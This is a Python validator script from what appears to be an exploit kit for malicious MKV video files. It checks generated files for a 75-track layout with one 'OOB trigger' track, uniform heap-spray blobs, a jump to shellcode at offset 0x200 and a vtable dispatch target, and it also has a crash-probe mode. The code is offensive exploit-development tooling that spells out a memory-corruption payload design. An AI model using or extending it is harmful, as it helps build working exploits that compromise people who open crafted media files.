#!/usr/bin/env python3
"""verify_mkv.py -- structural validator for the kit's generated MKVs.
Walks the EBML tree, counts tracks, and checks the spray blob layout byte
for byte. Run: python3 verify_mkv.py <file.mkv> [...]"""
import struct, sys

def read_vint(data, pos, keep_mask=True):
    b = data[pos]
    if b & 0x80:   length, val = 1, b & 0x7f
    elif b & 0x40: length, val = 2, b & 0x3f
    elif b & 0x20: length, val = 3, b & 0x1f
    elif b & 0x10: length, val = 4, b & 0x0f
    elif b & 0x08: length, val = 5, b & 0x07
    elif b & 0x04: length, val = 6, b & 0x03
    elif b & 0x02: length, val = 7, b & 0x01
    elif b & 0x01: length, val = 8, 0
    else: raise ValueError(f"bad vint at {pos}")
    for i in range(1, length):
        val = (val << 8) | data[pos + i]
    return val, length

CONTAINERS = {0x18538067, 0x1654ae6b, 0xae, 0x1549a966, 0x1f43b675, 0xe1}

def walk(data, start, end, depth=0, out=None):
    """Yield (id, data_start, size, depth) for each element in [start, end),
    recursing into known Matroska master elements."""
    pos = start
    while pos < end:
        # element ID: vint with marker kept
        id_val, id_len = read_vint(data, pos)
        id_val = int.from_bytes(data[pos:pos + id_len], "big")
        size, size_len = read_vint(data, pos + id_len)
        dstart = pos + id_len + size_len
        if dstart + size > end:
            raise ValueError(f"element 0x{id_val:x} at {pos} overruns parent")
        if out is not None:
            out.append((id_val, dstart, size, depth))
        if id_val in CONTAINERS and size > 0:
            walk(data, dstart, dstart + size, depth + 1, out)
        pos = dstart + size
    return pos == end

def validate(path):
    data = open(path, "rb").read()
    errors = []
    def ok(name, cond, detail=""):
        print(("  PASS  " if cond else "  FAIL  ") + name + ("   " + detail if detail else ""))
        if not cond: errors.append(name)

    print(f"== {path} ({len(data)} bytes) ==")
    elems = []
    try:
        complete = walk(data, 0, len(data), 0, elems)
        ok("EBML tree walks cleanly", complete and bool(elems))
    except ValueError as e:
        ok("EBML tree walks cleanly", False, str(e)); return errors

    ids = [e[0] for e in elems]
    ok("has EBML header 0x1a45dfa3", 0x1a45dfa3 in ids)
    ok("has Segment 0x18538067", 0x18538067 in ids)
    ok("has Info 0x1549a966", 0x1549a966 in ids)
    ok("has Tracks 0x1654ae6b", 0x1654ae6b in ids)
    ok("has Cluster 0x1f43b675", 0x1f43b675 in ids)

    # collect TrackEntry elements and their CodecPrivate blobs
    tracks = [e for e in elems if e[0] == 0xae]
    print(f"  info: {len(tracks)} TrackEntry elements")
    blobs = []
    for tid, ts, tsize, tdepth in tracks:
        sub = []
        walk(data, ts, ts + tsize, 0, sub)
        cp = [e for e in sub if e[0] == 0x63a2]
        if cp:
            blobs.append(data[cp[0][1]:cp[0][1] + cp[0][2]])
    ok("CodecPrivate found in tracks", bool(blobs), f"{len(blobs)} blobs")

    if len(blobs) == 75:
        ok("75 tracks (74 valid + 1 OOB trigger)", True)
        b = blobs[0]
        ok("blob is 0x1000 bytes", len(b) == 0x1000, f"{len(b)}")
        sb58 = struct.unpack_from("<Q", b, 0x58)[0]
        sb70 = struct.unpack_from("<Q", b, 0x70)[0]
        if sb70 == 0x4141414141414141:
            # stage-0 crash probe: int3 traps + marker vtable, by design
            print("  info: stage-0 crash-probe layout")
            ok("probe: blob[0] is int3 trap", b[0] == 0xcc, f"op=0x{b[0]:02x}")
            ok("probe: blob[0x70] crash marker", True, "0x4141414141414141")
            ok("probe: int3 fill from +0x200", b[0x200:0x210] == b"\xcc" * 16)
        else:
            jmp_rel = struct.unpack_from("<i", b, 1)[0]
            ok("blob[0] is jmp -> +0x200", b[0] == 0xe9 and 5 + jmp_rel == 0x200,
               f"op=0x{b[0]:02x} rel={jmp_rel} target={5+jmp_rel:#x}")
            ok("blob[0x58] spray base", sb58 != 0, f"0x{sb58:016x}")
            ok("blob[0x70] dispatch target", sb70 != 0, f"0x{sb70:016x}")
            # every 8-byte slot outside [0,0x100) and shellcode should equal spray base
            sb = sb58
            good = all(struct.unpack_from("<Q", b, o)[0] == sb
                       for o in range(0x100, 0x200, 8))
            ok("spray pattern uniform in 0x100..0x200", good)
            ok("shellcode present at +0x200", b[0x200:0x204] != b"\xcc\xcc\xcc\xcc",
               f"first bytes {b[0x200:0x208].hex()}")
        same = all(x == b for x in blobs)
        ok("all 75 blobs identical (uniform spray)", same)
    elif len(blobs) == 1:
        print("  info: single-track control file")
        b = blobs[0]
        ok("control: vorbis ident header present", b[:7] == b"\x01vorbis",
           f"head {b[:7]!r}")
        ok("control: 0x01 packet type", b[0] == 0x01)
        chans = b[11] if len(b) > 11 else -1
        rate = struct.unpack_from("<I", b, 12)[0] if len(b) > 15 else -1
        ok("control: 2ch/48000Hz", chans == 2 and rate == 48000, f"{chans}ch {rate}Hz")
    else:
        ok("track count is 75 or 1", False, f"{len(tracks)} tracks")
    print()
    return errors

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("usage: verify_mkv.py <file.mkv> [...]"); sys.exit(2)
    all_err = []
    for p in sys.argv[1:]:
        all_err += validate(p)
    print("RESULT:", "ALL CHECKS PASSED" if not all_err else f"{len(all_err)} FAILURES")
    sys.exit(1 if all_err else 0)
